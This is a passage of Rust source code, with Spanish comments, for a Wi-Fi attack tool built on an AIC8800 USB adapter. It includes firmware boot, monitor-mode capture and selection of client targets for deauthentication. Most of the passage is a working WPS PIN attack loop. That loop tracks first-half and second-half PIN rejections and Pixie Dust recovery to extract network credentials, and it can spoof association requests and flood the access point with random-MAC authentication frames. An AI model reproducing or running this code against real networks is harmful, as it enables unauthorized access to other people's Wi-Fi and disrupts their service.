                    a1: f[4..10].try_into().ok()?,
                    a2: f[10..16].try_into().ok()?,
                    a3: f[16..22].try_into().ok()?,
                    len: pl,
                    rssi,
                },
                f,
            ));
        }
    }
}

fn rx_frames(db: &[u8], n: usize) -> RxFrames<'_> {
    RxFrames::new(db, n)
}

fn is_group(addr: [u8; 6]) -> bool {
    addr[0] & 0x01 != 0
}

/// MAC del cliente de `bssid` que prueba esta trama, si la prueba.
/// - **Data**: como siempre (a1/a2/a3 con el BSSID y el otro extremo unicast).
/// - **Control** (HE Trigger=2, BlockAckReq=8, BlockAck=9): prueba que el otro
///   extremo está asociado y transmitiendo (un BlockAck solo existe entre dos
///   MACs emparejadas). Medido 2026-12-09: en 5 GHz solo llegaban BlockAck del
///   AP y ningún data unicast → "candidates=0" aunque el AP tuviera tráfico;
///   la causa del data perdido era la agregación USB en RX (ver `RxFrames`).
/// - **Gestión** (assoc req=0, reassoc req=2, auth=11 del STA al AP).
fn peer_candidate(fc: u16, a1: [u8; 6], a2: [u8; 6], a3: [u8; 6], bssid: [u8; 6]) -> Option<[u8; 6]> {
    let ftype = (fc >> 2) & 3;
    let fsub = (fc >> 4) & 0xf;
    let peer = |x: [u8; 6]| if x == bssid || is_group(x) { None } else { Some(x) };
    match (ftype, fsub) {
        (2, _) => {
            if a1 == bssid { peer(a2) }
            else if a2 == bssid { peer(a1) }
            else if a3 == bssid { peer(a1).or_else(|| peer(a2)) }
            else { None }
        }
        (1, 2) | (1, 8) | (1, 9) => {
            if a1 == bssid { peer(a2) } else if a2 == bssid { peer(a1) } else { None }
        }
        (0, 0) | (0, 2) | (0, 11) => {
            if a1 == bssid { peer(a2) } else { None }
        }
        _ => None,
    }
}

fn print_candidates(cands: &[([u8; 6], u32)]) {
    if cands.is_empty() { return; }
    let list = cands.iter().take(8)
        .map(|(m, n)| format!("{}({n})", mac_str(m)))
        .collect::<Vec<_>>().join(" ");
    println!("AIC_DEAUTH_CLIENT candidatos: {list}");
}

fn open_mon_pcap(path: Option<&str>) -> Option<std::fs::File> {
    let path = path?;
    use std::io::Write as _;
    match std::fs::File::create(path) {
        Ok(mut f) => {
            if f.write_all(&pcap_global_header()).is_ok() {
                println!("monitor pcap={path} (DLT 105, 802.11 crudo)");
                Some(f)
            } else { println!("ERROR: no se pudo escribir la cabecera del pcap {path}"); None }
        }
        Err(e) => { println!("ERROR: no se pudo crear el pcap {path}: {e}"); None }
    }
}

fn monitor_p(h: &DeviceHandle<Context>, buf: &mut [u8], freq: u16, secs: u64, pcap_path: Option<&str>) -> usize {
    let Some(v) = start_monitor_vif(h, buf) else { return 0 };
    if !set_monitor_channel(h, buf, freq) {
        println!("monitor channel {freq} MHz: configuration failed");
        return 0;
    }
    let mut pcap = open_mon_pcap(pcap_path);
    monitor_listen(h, v, freq, secs, &mut pcap)
}

/// Devuelve (total_frames, canales_escuchados_de_verdad). 1.0.109: un
/// canal que no se pudo sintonizar se SALTA (antes `break`: la sesión
/// entera moría en la 1ª frecuencia problemática y la medición de clientes
/// se quedaba en 1/8 canales, medido 2026-12-11 12:06).
fn monitor_multi_p(h: &DeviceHandle<Context>, buf: &mut [u8], freqs: &[u16], secs: u64, pcap_path: Option<&str>) -> (usize, usize) {
    let Some(v) = start_monitor_vif(h, buf) else { return (0, 0) };
    let mut total = 0;
    let mut listened = 0usize;
    let mut pcap = open_mon_pcap(pcap_path);
    for &freq in freqs {
        if !set_monitor_channel(h, buf, freq) {
            println!("monitor channel {freq} MHz: configuration failed; se SALTA esta frecuencia y se sigue con el resto");
            continue;
        }
        listened += 1;
        total += monitor_listen(h, v, freq, secs, &mut pcap);
    }
    println!("monitor multi: total frames={total} listened={listened}/{} channels", freqs.len());
    (total, listened)
}

fn parse_beac(payload: &[u8]) -> (String, Option<u8>) {
    let mut ssid = String::new();
    let mut chan = None;
    if payload.len() < 36 { return (ssid, chan); }
    let mut i = 36usize;
    while i + 2 <= payload.len() {
        let eid = payload[i];
        let elen = payload[i + 1] as usize;
        if i + 2 + elen > payload.len() { break; }
        let body = &payload[i + 2..i + 2 + elen];
        match eid {
            0 => ssid = String::from_utf8_lossy(body).to_string(),
            3 if !body.is_empty() => chan = Some(body[0]),
            _ => {}
        }
        i += 2 + elen;
    }
    (ssid, chan)
}

fn mac_str(b: &[u8]) -> String {
    b.iter().map(|x| format!("{x:02x}")).collect::<Vec<_>>().join(":")
}

fn parse_mac(s: &str) -> Option<[u8; 6]> {
    let parts: Vec<u8> = s.split([':', '-']).filter_map(|p| u8::from_str_radix(p, 16).ok()).collect();
    if parts.len() != 6 { None } else { Some(parts.try_into().ok()?) }
}

fn upload_fw(h: &DeviceHandle<Context>, buf: &mut [u8], data: &[u8], base_addr: u32) -> bool {
    let mut off = 0usize;
    let total = data.len();
    while off < total {
        let chunk = (total - off).min(1024);
        let mut params = Vec::with_capacity(8 + chunk);
        params.extend_from_slice(&(base_addr + off as u32).to_le_bytes());
        params.extend_from_slice(&(chunk as u32).to_le_bytes());
        params.extend_from_slice(&data[off..off + chunk]);
        let r = send_c(h, buf, "DBG_MEM_BLOCK_WRITE", DBG_MEM_BLOCK_WRITE_REQ, TASK_DBG,
            &params, DBG_MEM_BLOCK_WRITE_CFM, 2000);
        if r.is_none() {
            println!("  firmware upload FAIL at offset {off}");
            return false;
        }
        off += chunk;
        if off.is_multiple_of(1024 * 64) || off >= total {
            println!("  uploaded {off}/{total} bytes");
        }
    }
    println!("  firmware upload OK: {total} bytes at 0x{base_addr:08x}");
    true
}

fn mem_write(h: &DeviceHandle<Context>, buf: &mut [u8], addr: u32, val: u32) -> bool {
    let mut params = Vec::with_capacity(8);
    params.extend_from_slice(&addr.to_le_bytes());
    params.extend_from_slice(&val.to_le_bytes());
    send_c(h, buf, "DBG_MEM_WRITE", DBG_MEM_WRITE_REQ, TASK_DBG, &params, DBG_MEM_WRITE_CFM, 2000).is_some()
}

/// DBG_MEM_MASK_WRITE: addr + mask + val (lo usa el vendor para 0x40506024).
fn mem_mask_write(h: &DeviceHandle<Context>, buf: &mut [u8], addr: u32, mask: u32, val: u32) -> bool {
    let mut params = Vec::with_capacity(12);
    params.extend_from_slice(&addr.to_le_bytes());
    params.extend_from_slice(&mask.to_le_bytes());
    params.extend_from_slice(&val.to_le_bytes());
    send_c(h, buf, "DBG_MEM_MASK_WRITE", DBG_MEM_MASK_WRITE_REQ, TASK_DBG, &params,
        DBG_MEM_MASK_WRITE_CFM, 2000).is_some()
}

/// DBG_MEM_READ: el CFM trae memaddr(4) + memdata(4) en los params.
fn mem_read(h: &DeviceHandle<Context>, buf: &mut [u8], addr: u32) -> Option<u32> {
    let p = send_c(h, buf, "DBG_MEM_READ", DBG_MEM_READ_REQ, TASK_DBG, &addr.to_le_bytes(),
        DBG_MEM_READ_CFM, 2000)?;
    if p.len() >= 8 {
        Some(u32::from_le_bytes([p[4], p[5], p[6], p[7]]))
    } else { None }
}

/// Abre el AIC8800 en cualquiera de sus dos modos (ROM 8D80 o firmware 8D83).
/// Se usa tras un reset para detectar en que PID ha re-enumerado.
fn open_any() -> Option<(DeviceHandle<Context>, u16)> {
    let ctx = Context::new().ok()?;
    for dev in ctx.devices().ok()?.iter() {
        if let Ok(d) = dev.device_descriptor() {
            if d.vendor_id() == VID && (d.product_id() == PID_ROM || d.product_id() == PID_FW) {
                let pid = d.product_id();
                let h = dev.open().ok()?;
                h.set_auto_detach_kernel_driver(true).ok();
                // No tocar la configuracion activa: hacerlo resetea el chip y
                // invalida el handle bajo WinUSB.
                let _ = h.claim_interface(0);
                set_endpoints_from_descriptor(&h);
                let _ = h.clear_halt(ep_out());
                let _ = h.clear_halt(ep_in());
                return Some((h, pid));
            }
        }
    }
    None
}

/// Secuencia de arranque del bootloader, IDENTICA a la del driver del vendor
/// (medida con USBPcap sobre el ROM 8D80, 326 mensajes):
///   READ 0x40500000 / 0x00000004 / 0x40100020
///   WRITE 0x40100020=3, 0x40500010=2
///   MASK_WRITE 0x40506024 (mask 0xff) = 0xdf
///   BLOCK WRITE 1024 B desde 0x00120000 (fmacfw_8800d80_u02.bin, 324720 B)
///   READ 0x00120000 (verificacion)  ->  START_APP 0x00120000 arg=1
fn rom_boot(h: &DeviceHandle<Context>, path: &str, base_addr: u32) -> bool {
    let mut buf = [0u8; 1024];

    // El ROM necesita ~3 s tras enumerar antes de atender el bulk (medido:
    // el vendor manda su primer mensaje a los 3.008 s del SET_CONFIGURATION).
    if std::env::var("AIC_NOSETTLE").is_ok() {
        println!("  (AIC_NOSETTLE: sin espera)");
    } else {
        println!("  esperando 3 s a que el ROM este listo...");
        std::thread::sleep(Duration::from_secs(3));
    }
    let _ = h.read_bulk(ep_in(), &mut buf, Duration::from_millis(50));

    match mem_read(h, &mut buf, REG_CHIP_ID) {
        Some(v) => println!("  chip_id_reg=0x{v:08x} chip_id=0x{:02x} -> BULK OK", (v >> 16) as u8),
        None => { println!("  DBG_MEM_READ sin respuesta en ROM. Abortando."); return false; }
    }
    if let Some(v) = mem_read(h, &mut buf, 0x0000_0004) {
        println!("  sub_id_reg=0x{v:08x}");
    }
    if let Some(v) = mem_read(h, &mut buf, 0x4010_0020) {
        println!("  reg 0x40100020 = 0x{v:08x}");
    }
    // system_config del D80 (valores exactos del vendor)
    if !mem_write(h, &mut buf, 0x4010_0020, 0x0000_0003) { println!("  write 0x40100020 fallo"); }
    if !mem_write(h, &mut buf, 0x4050_0010, 0x0000_0002) { println!("  write 0x40500010 fallo"); }
    if !mem_mask_write(h, &mut buf, 0x4050_6024, 0xff, 0xdf) { println!("  mask write 0x40506024 fallo"); }

    let data = match std::fs::read(path) {
        Ok(d) => d,
        Err(e) => { println!("  no puedo leer {path}: {e}"); return false; }
    };
    println!("  fw {} bytes -> 0x{base_addr:08x}", data.len());
    if !upload_fw(h, &mut buf, &data, base_addr) { return false; }

    // Verificacion: el vendor relee la primera palabra antes de arrancar.
    if let Some(v) = mem_read(h, &mut buf, base_addr) {
        println!("  readback 0x{base_addr:08x} = 0x{v:08x}");
    }

    // START_APP: el chip se resetea y reenumera como 8D83; puede no responder.
    let params = [base_addr.to_le_bytes().as_slice(), 1u32.to_le_bytes().as_slice()].concat();
    match send_c(h, &mut buf, "DBG_START_APP", DBG_START_APP_REQ, TASK_DBG, &params,
                 DBG_START_APP_CFM, 500) {
        Some(_) => println!("  START_APP CFM ok"),
        None => println!("  START_APP sin CFM (normal: el chip se resetea)"),
    }
    true
}

fn start_app(h: &DeviceHandle<Context>, buf: &mut [u8], addr: u32) -> bool {    let params = [addr.to_le_bytes().as_slice(), 1u32.to_le_bytes().as_slice()].concat();
    let r = send_c(h, buf, "DBG_START_APP", DBG_START_APP_REQ, TASK_DBG,
        &params, DBG_START_APP_CFM, 2000);
    if let Some(p) = r {
        let st = u32::from_le_bytes(p[..4].try_into().unwrap_or([0;4]));
        println!("  start_app status={st}");
        return st == 0;
    }
    println!("  start_app: no CFM");
    false
}

/// Enlace inalámbrico ya listo (vif monitor + canal) para los intentos WPS.
struct WpsLink {
    vif: u8,
    bssid: [u8; 6],
    sta: [u8; 6],
    ssid: Vec<u8>,
    rsn_ie: Option<Vec<u8>>,
    /// Frecuencia del objetivo (MHz): decide el rate fijo 6M en 5 GHz.
    freq: u16,
    stale: bool,
    assocspoof: bool,
    flood_ap: bool,
    /// PBC (Push Button): M1 anuncia DevPasswordID=PBC y se usa PIN 00000000.
    pbc: bool,
    /// IE WPS del (Re)Association Request elegido en el setup (full, estandar
    /// opt-in o override AIC_WPS_IE_FILE); se reutiliza en los refrescos.
    assoc_ie: Vec<u8>,
    /// Clave privada DH reutilizada entre intentos (la sesion M1-M8 se
    /// regenera con nuevo nonce/UUID por PIN; el enlace asociado se conserva).
    privk: num_bigint::BigUint,
}

/// Envío de una trama de gestión/EAP por la vif monitor (igual que el prototipo).
fn wps_send_data(h: &DeviceHandle<Context>, vif: u8, f: &[u8], wait_cfm: bool, freq: u16) -> String {
    // MGMT frames (type 0) usan TXU_CNTRL_MGMT (probado cont.176/187).
    // Data/EAPOL frames no deben llevar flag MGMT, salvo el knob de prueba
    // AIC_WPS_DATA_MGMT=1 (cont.194): la única diferencia no probada es que la
    // cola VO/mgmt acepte data; se prueba sobre la vif monitor que sí OTA.
    let fc = if f.len() >= 2 { u16::from_le_bytes([f[0], f[1]]) } else { 0 };
    let ftype = (fc >> 2) & 0x3;
    let data_plain = std::env::var("AIC_WPS_DATA_PLAIN").ok().as_deref() == Some("1")
        || std::path::Path::new(r"C:\Users\Public\aic_wps_data_plain.flag").exists();
    let data_mgmt = ftype != 0 && !data_plain;
    let data_staid_ff = ftype != 0 && !data_plain;
    let flags = if ftype == 0 || data_mgmt { TXU_CNTRL_MGMT } else { 0 };
    let staid = if ftype == 0 || data_staid_ff { 0xFF } else { 0 };
    let data_fixed = std::env::var("AIC_WPS_DATA_FIXED").ok().as_deref() == Some("1")
        || std::path::Path::new(r"C:\Users\Public\aic_wps_data_fixed.flag").exists();
    let fixed = data_fixed && ftype != 0;
    let status = wps_tx_status(freq, fixed, !fixed);
    let pkt = build_aic_data_packet(f, vif, staid, status, flags);
    match send_aic_data(h, &pkt, wait_cfm) {
        Ok(Some(c)) => format!("cfm(txdone={} status={})", c.tx_done(), c.status),
        Ok(None) => "sin-cfm".to_string(),
        Err(e) => format!("err({e})"),
    }
}

#[derive(Default)]
struct WpsAttemptReport {
    identity: bool,
    m1: bool,
    m2: bool,
    pubr_len: usize,
    m3: bool,
    m4: bool,
    m5: bool,
    m6: bool,
    m7: bool,
    m8: bool,
    cred: Option<Credential>,
    cfg_error: Option<u16>,
    eap_fail: bool,
    eap_success: bool,
    /// El AP respondio M2D y se le contesto con WSC_ACK (no prueba el PIN).
    m2d: bool,
    /// Reintentos de M2D ya hechos en la sonda manual (0 en el bucle/Auto).
    m2d_retries: u32,
    data_ap: u32,
    assoc_status: Option<u16>,
    first_half_rejected: Option<u16>,
    second_half_rejected: Option<u16>,
    locked: Option<u16>,
    cancelled: bool,
    inconclusive: Option<String>,
    /// PIN probado de este intento; se reporta cuando M4+M6 lo confirman.
    pin: Option<[u8; 8]>,
    /// Pixie live recuperó el PIN (solo ruta registrador); false en enrollee.
    pixie_ok: bool,
}

impl WpsAttemptReport {
    fn outcome(&self) -> PinAttemptOutcome {
        if let Some(c) = &self.cred {
            return PinAttemptOutcome::Credential(c.clone());
        }
        if self.cancelled {
            return PinAttemptOutcome::Cancelled;
        }
        if let Some(c) = self.second_half_rejected {
            return PinAttemptOutcome::SecondHalfRejected(c);
        }
        if let Some(c) = self.first_half_rejected {
            return PinAttemptOutcome::FirstHalfRejected(c);
        }
        if self.m4 && self.m6 {
            if let Some(pin) = self.pin {
                return PinAttemptOutcome::PinConfirmed(pin);
            }
        }
        if let Some(c) = self.locked {
            return PinAttemptOutcome::Locked(c);
        }
        let reason = self.inconclusive.clone().unwrap_or_else(|| {
            if !self.m1 {
                "sin M1 (timeout esperando Identity/ventana EAP)".to_string()
            } else if !self.m2 {
                if self.m2d {
                    "M2D del AP contestado con WSC_ACK; sin M2".to_string()
                } else {
                    "sin M2 del AP".to_string()
                }
            } else if !self.m3 {
                "sin M3 (cripto/atributos)".to_string()
            } else if !self.m4 {
                "sin M4 del AP".to_string()
            } else if self.m4 && self.cfg_error != Some(0) {
                format!("M4 rechazado cfg_error={:?}", self.cfg_error)
            } else if !self.m5 {
                "M4 ok sin M5".to_string()
            } else if !self.m6 {
                "sin M6 del AP".to_string()
            } else if !self.m7 {
                "M6 ok sin M7".to_string()
            } else if !self.m8 {
                "M7 enviado sin M8 del AP (sin credencial/PSK)".to_string()
            } else {
                "M8 recibido sin Credential parseable".to_string()
            }
        });
        PinAttemptOutcome::Inconclusive(reason)
    }
}

struct InconclusiveRetryResult {
    rep: WpsAttemptReport,
    outcome: PinAttemptOutcome,
    retries: u64,
}

/// Reintenta el MISMO PIN ante Inconclusive (M2D del registrador, timeout de
/// M1/M2/M3, transporte): no los trata como PIN incorrecto. El predicado
/// `should_retry` decide si el intento merece reintento: solo se repite cuando
/// el AP participó (M2/M4/M6/M8); M2D (registrador sin sesión) y la ausencia
/// de respuesta EAP se abortan a la primera para que Auto caiga al handshake.
/// Tras max_retries reintentos sigue Inconclusive y el bucle aborta con el
/// motivo anotado. Si un reintento da otro desenlace (credencial/PIN/bloqueo),
/// se devuelve ese.
fn retry_inconclusive<F, P>(attempt: &mut F, max_retries: u32, mut should_retry: P) -> InconclusiveRetryResult
where
    F: FnMut(u32) -> (WpsAttemptReport, PinAttemptOutcome),
    P: FnMut(&WpsAttemptReport, &PinAttemptOutcome) -> bool,
{
    let (mut rep, mut outcome) = attempt(0);
    let mut retries = 0u64;
    while matches!(&outcome, PinAttemptOutcome::Inconclusive(_))
        && retries < max_retries as u64
        && should_retry(&rep, &outcome)
    {
        retries += 1;
        let (r2, o2) = attempt(retries as u32);
        rep = r2;
        outcome = o2;
    }
    if retries > 0 {
        if let PinAttemptOutcome::Inconclusive(r) = &outcome {
            let note = format!("{} (tras {} reintentos)", r, retries);
            outcome = PinAttemptOutcome::Inconclusive(note);
        }
    }
    InconclusiveRetryResult { rep, outcome, retries }
}

/// Registra el estado de asociación sin degradar un `Some(0)` ya confirmado.
/// Un refresco de AssocReq mientras se espera EAP recibe status 17 ("ya
/// asociado") y no debe convertir una asociación correcta en fallida.
fn keep_assoc_status(slot: &mut Option<u16>, seen: Option<u16>) {
    if *slot == Some(0) {
        return;
    }
    if let Some(s) = seen {
        *slot = Some(s);
    }
}

/// Ventana para que el AP muestre la primera evidencia EAP (Identity/WSC_Start/
/// M2/M2D/EAP-fail) desde el EAPOL-Start del intento. Si no aparece, el AP no
/// está enrolando: el intento termina sin agotar `stepTimeoutMs` y, en Auto,
/// se cae al handshake en segundos. Config `wps.responseTimeoutMs`
/// (env `AIC_WPS_RESPONSE_TIMEOUT_MS`); nunca excede el timeout del paso.
fn wps_response_timeout(step_timeout: Duration, env_ms: Option<u64>) -> Duration {
    let step_ms = step_timeout.as_millis().max(1) as u64;
    let lo = 1000.min(step_ms);
    let ms = env_ms.unwrap_or(6000).clamp(lo, step_ms);
    Duration::from_millis(ms)
}

fn wps_response_timeout_now(step_timeout: Duration) -> Duration {
    let env_ms = std::env::var("AIC_WPS_RESPONSE_TIMEOUT_MS")
        .ok()
        .and_then(|v| v.trim().parse::<u64>().ok());
    wps_response_timeout(step_timeout, env_ms)
}

/// 1.0.148: la sonda manual puede reintentar un M2D con una sesión WPS nueva
/// (nuevo nonce/UUID) antes de rendirse. El bucle PIN/Auto no lo usa: sigue
/// cortando en M2D para no quemar intentos. Default 0 en CLI directo; la app
/// inyecta `wps.m2dRetries` (default 2).
fn wps_m2d_retries() -> u32 {
    std::env::var("AIC_WPS_M2D_RETRIES")
        .ok()
        .and_then(|v| v.trim().parse::<u32>().ok())
        .unwrap_or(0)
        .clamp(0, 5)
}

fn wps_m2d_retry_delay_ms() -> u64 {
    std::env::var("AIC_WPS_M2D_RETRY_DELAY_MS")
        .ok()
        .and_then(|v| v.trim().parse::<u64>().ok())
        .unwrap_or(1000)
        .clamp(0, 10_000)
}

/// La sonda manual sigue reintentando M2D solo con presupuesto y mientras el
/// último intento recibió M2D. El bucle PIN/Auto no usa esta función.
fn wps_m2d_retry_should_continue(rep: &WpsAttemptReport, done: u32, max: u32) -> bool {
    rep.m2d && done < max
}

/// Solo se reintenta el mismo PIN si el AP llegó a participar en el
/// intercambio WPS (M2/M4/M6/M8 reales): un stall tras progreso puede ser
/// transitorio. M2D (registrador sin sesión activa), la ausencia de respuesta
/// EAP y un stall antes de M2 no se reintentan: no son fallo del PIN y en Auto
/// solo quemarían el timeout.
fn wps_should_retry_inconclusive(rep: &WpsAttemptReport) -> bool {
    rep.m2 || rep.m4 || rep.m6 || rep.m8
}

fn wps_mask(pin: &[u8]) -> String {
    let _ = pin;
    "********".to_string()
}

/// F4: Detener del bucle WPS (lo escribe el comando Tauri `aic_wps_cancel`).
fn wps_cancel_requested() -> bool {
    std::env::var("AIC_WPS_CANCEL_FILE")
        .ok()
        .filter(|s| !s.is_empty())
        .map(|p| std::path::Path::new(&p).exists())
        .unwrap_or(false)
}

/// UN intento M1–M8 sobre el enlace ya asociado (E0-46 F3/F4). No re-asocia:
/// el bucle reutiliza el enlace y solo regenera la sesión WPS por PIN.
fn wps_pin_attempt(
    h: &DeviceHandle<Context>,
    link: &WpsLink,
    pin: &[u8; 8],
    timeout: Duration,
) -> WpsAttemptReport {
    use rand::RngCore;
    let mut rng = rand::thread_rng();
    let mut db = vec![0u8; RX_URB_BUF];
    let bssid = link.bssid;
    let sta = link.sta;
    let send11 = |f: &[u8]| -> String { wps_send_data(h, link.vif, f, false, link.freq) };
    let send11w = |f: &[u8]| -> String { wps_send_data(h, link.vif, f, true, link.freq) };
    let mut rep = WpsAttemptReport::default();
    rep.pin = Some(*pin);
    if wps_cancel_requested() {
        rep.cancelled = true;
        return rep;
    }
    // EAPOL-Start del nuevo intento.
    let estart = build_aic_eapol_start(bssid, sta);
    let mut tx_estart = String::new();
    for _ in 0..2 {
        tx_estart = send11w(&estart);
        std::thread::sleep(Duration::from_millis(150));
    }
    println!("AIC_WPS_PROBE attempt estart={}", tx_estart);
    let estart_at = Instant::now();
    let mut last_estart2 = Instant::now();
    let mut last_flood = Instant::now();
    let mut last_m1_resend = Instant::now();
    let mut last_assoc_spam = Instant::now();
    // 1.0.134: en modo no-stale no se reenviaba EAPOL-Start tras los dos
    // iniciales; si el AP está en HELD tras un M2D o ignora los primeros,
    // el intento esperaba el timeout completo sin volver a preguntar. Se
    // reenvía mientras no haya respuesta EAP (sin Identity/Start/M1).
    let mut last_estart_resend = Instant::now();
    let mut last_assoc_refresh = Instant::now();
    let mut last_assoc_resp_log: Option<u16> = None;
    let mut identity_eid: u8 = 0;
    let mut identity_at: Option<Instant> = None;
    let mut start_eid: u8 = 0;
    let mut start_received = false;
    let mut m1_id_used: u8 = 0;
    let mut m1_bytes: Vec<u8> = Vec::new();
    let mut m3_bytes: Vec<u8> = Vec::new();
    let mut m5_bytes: Vec<u8> = Vec::new();
    let mut m7_bytes: Vec<u8> = Vec::new();
    let mut eap_counter: u8 = 1;
    // Reensamblado de fragmentos EAP-WSC del AP (flags MF/LF).
    let mut frag: Option<(u8, Vec<u8>)> = None;
    // Diagnóstico: data frames del AP que no se parsean como EAPOL/EAP.
    let mut dbg_data_ap = 0u32;
    // Sesión enrollee nueva por PIN (nonce/UUID nuevos; privk DH reutilizada).
    let mut nonce_e = [0u8; 16];
    rng.fill_bytes(&mut nonce_e);
    let mut uuid_e = [0u8; 16];
    {
        use sha2::{Digest, Sha256};
        let mut hasher = Sha256::new();
        hasher.update(sta);
        hasher.update(nonce_e);
        uuid_e.copy_from_slice(&hasher.finalize()[..16]);
    }
    let mut wps_session = EnrolleeSession::new(sta, uuid_e, nonce_e, link.privk.clone());
    // 1.0.140: el registrador cierra la sesion con M2D; el intento termina
    // alli (sin bucle de espera de boton) y Auto cae al handshake.
    let response_timeout = wps_response_timeout_now(timeout);
    let deadline = Instant::now() + timeout;
    let mut ap_eap_seen = false;
    while Instant::now() < deadline {
        if wps_cancel_requested() {
            rep.cancelled = true;
            break;
        }
        // Gate de respuesta: si el AP no inicia EAP en la ventana corta, no
        // esta enrolando. Devolver inconcluso con token propio (sin retry).
        if !ap_eap_seen && estart_at.elapsed() >= response_timeout {
            rep.inconclusive = Some(format!(
                "sin_respuesta_eap: el AP no inicio EAP (sin Identity/WSC_Start/M2/M2D) en {} ms",
                response_timeout.as_millis()
            ));
            println!(
                "AIC_WPS_PROBE sin_respuesta_eap tras {} ms (AP sin respuesta al inicio WPS)",
                response_timeout.as_millis()
            );
            break;
        }
        // 1.0.134: mientras el AP no inicie EAP (sin Identity ni WSC_Start)
        // se reenvía EAPOL-Start cada 1 s (modo no-stale). Cubre el HELD del
        // registrador tras M2D y APs que ignoran los dos inicios iniciales.
        if !link.stale && !rep.identity && !start_received && !rep.m1
            && last_estart_resend.elapsed() >= Duration::from_millis(1000)
        {
            last_estart_resend = Instant::now();
            let tx = send11w(&estart);
            println!("AIC_WPS_PROBE estart_resend={}", tx);
        }
        // M1 solo tras EAP-Request Expanded WSC_Start (hostap: WAIT_START).
        // En modo stale (sin Start) se mantiene el fallback diagnostico a 4 s.
        // 1.0.140: algunos APs con PBC activo no mandan Start y esperan M1 tras
        // la Identity; se envia M1 a los 2 s sin Start (id de la Identity).
        if !rep.m1 && (start_received
            || (link.stale && estart_at.elapsed() > Duration::from_secs(4))
            || identity_at.map(|t| t.elapsed() > Duration::from_secs(2)).unwrap_or(false)) {
            let m1 = if link.pbc { wps_session.build_m1_pbc() } else { wps_session.build_m1() };
            m1_bytes = m1.clone();
            m1_id_used = if start_received { start_eid } else if rep.identity { identity_eid } else { eap_counter };
            let eap = build_eap_wfa(2, m1_id_used, 0x04, &m1);
            eap_counter = eap_counter.wrapping_add(1);
            let frame = build_aic_eap_frame(bssid, sta, &eap);
            println!("AIC_WPS_PROBE m1_tx={} (id={} start={} identity={})",
                send11w(&frame), m1_id_used, start_received, rep.identity);
            rep.m1 = true;
            println!("AIC_WPS_PROBE m1_sent len={}", m1.len());
        }
        if rep.m8 && rep.cred.is_some() {
            break;
        }
        if link.assocspoof && link.stale && last_assoc_spam.elapsed() >= Duration::from_millis(20) {
            last_assoc_spam = Instant::now();
            let f = build_aic_assoc_req_wps_ie(
                bssid, sta, &link.ssid, link.rsn_ie.as_deref(), &link.assoc_ie);
            let _ = send11(&f);
        }
        if link.stale && !rep.m2 {
            if rep.m1 && last_m1_resend.elapsed() >= Duration::from_secs(1) {
                last_m1_resend = Instant::now();
                let eap = build_eap_wfa(2, m1_id_used, 0x04, &m1_bytes);
                let frame = build_aic_eap_frame(bssid, sta, &eap);
                let _ = send11(&frame);
                println!("AIC_WPS_PROBE m1_resend (stale)");
            }
            if last_estart2.elapsed() >= Duration::from_millis(20) {
                last_estart2 = Instant::now();
                let f = build_aic_eapol_start(bssid, sta);
                let _ = send11(&f);
            }
        }
        if !link.stale {
            // 1.0.135: si el AP no inicia EAP (sin Identity/Start/M1) se
            // refresca el AssocReq con IE WPS cada 3 s: la vif monitor no
            // ACKea Auth/AssocResp y un re-Assoc puede re-disparar el WPS del AP.
            if !rep.identity && !start_received && !rep.m1
                && last_assoc_refresh.elapsed() >= Duration::from_secs(3)
            {
                last_assoc_refresh = Instant::now();
                let f = build_aic_assoc_req_wps_ie(
                    bssid, sta, &link.ssid, link.rsn_ie.as_deref(), &link.assoc_ie);
                let tx = send11(&f);
                println!("AIC_WPS_PROBE assoc_refresh={}", tx);
            }
            // 1.0.135: M1 reenviado cada 2 s en modo no-stale si el AP no
            // responde M2 (perdida OTA o registrador que aun no contesto).
            if rep.m1 && !rep.m2 && last_m1_resend.elapsed() >= Duration::from_secs(2) {
                last_m1_resend = Instant::now();
                let eap = build_eap_wfa(2, m1_id_used, 0x04, &m1_bytes);
                let frame = build_aic_eap_frame(bssid, sta, &eap);
                let tx = send11w(&frame);
                println!("AIC_WPS_PROBE m1_resend tx={}", tx);
            }
        }
        if link.flood_ap && !rep.identity && !rep.m2 && last_flood.elapsed() >= Duration::from_millis(20) {
            last_flood = Instant::now();
            let mut mac = [0u8; 6];
            rng.fill_bytes(&mut mac);
            mac[0] = (mac[0] & 0xFE) | 0x02;
            let f = build_aic_mgmt_frame(0x00B0, bssid, mac, bssid, &[0, 0, 1, 0, 0, 0]);
            let _ = send11(&f);
        }
        let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(if link.stale { 20 } else { 300 })) {
            Ok(n) => n,
            Err(_) => continue,
        };
        for (rf, f) in rx_frames(&db, n) {
            let ft = (rf.fc >> 2) & 3;
            let st = (rf.fc >> 4) & 0xf;
            if ft == 0 && st == 1 && rf.a1 == sta && f.len() >= 28 {
                let status = u16::from_le_bytes([f[26], f[27]]);
                // El refresco de AssocReq (cada 3 s esperando EAP) recibe
                // AssocResp 17 ("ya asociado"); nunca debe degradar un
                // Some(0) ya confirmado (medido 08:47:38, cont.254).
                if rep.assoc_status != Some(0) {
                    keep_assoc_status(&mut rep.assoc_status, Some(status));
                }
                if last_assoc_resp_log != Some(status) {
                    last_assoc_resp_log = Some(status);
                    println!("AIC_WPS_PROBE assoc_resp status={status}");
                }
                continue;
            }
            if ft != 2 {
                continue;
            }
            if rf.a2 == bssid {
                rep.data_ap += 1;
                if parse_eapol_eap(f, rf.fc).is_none() && dbg_data_ap < 8 {
                    dbg_data_ap += 1;
                    let pat = [0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e];
                    let snap_at = f.windows(8).position(|w| w == pat);
                    let head: String = f.iter().take(48).map(|b| format!("{b:02x}")).collect();
                    let prot = if f.len() >= 2 && (u16::from_le_bytes([f[0], f[1]]) & 0x4000) != 0 { 1 } else { 0 };
                    println!("AIC_WPS_PROBE data_ap fc=0x{:04x} len={} prot={} snap_at={:?} head={}",
                        rf.fc, f.len(), prot, snap_at, head);
                }
            }
            let Some((code, eid, etype, boff)) = parse_eapol_eap(f, rf.fc) else { continue };
            if rf.a2 != bssid {
                continue;
            }
            ap_eap_seen = true;
            println!("AIC_WPS_PROBE_FRAME code={code} id={eid} type=0x{etype:02x} len={}", f.len());
            if code == 4 {
                rep.eap_fail = true;
                println!("AIC_WPS_PROBE eap_failure");
                if rep.m3 {
                    if rep.m5 {
                        rep.second_half_rejected = Some(CFG_DEV_PWD_AUTH_FAILURE);
                    } else {
                        rep.first_half_rejected = Some(CFG_DEV_PWD_AUTH_FAILURE);
                    }
                    if rep.cfg_error.is_none() {
                        rep.cfg_error = Some(CFG_DEV_PWD_AUTH_FAILURE);
                    }
                    return rep;
                }
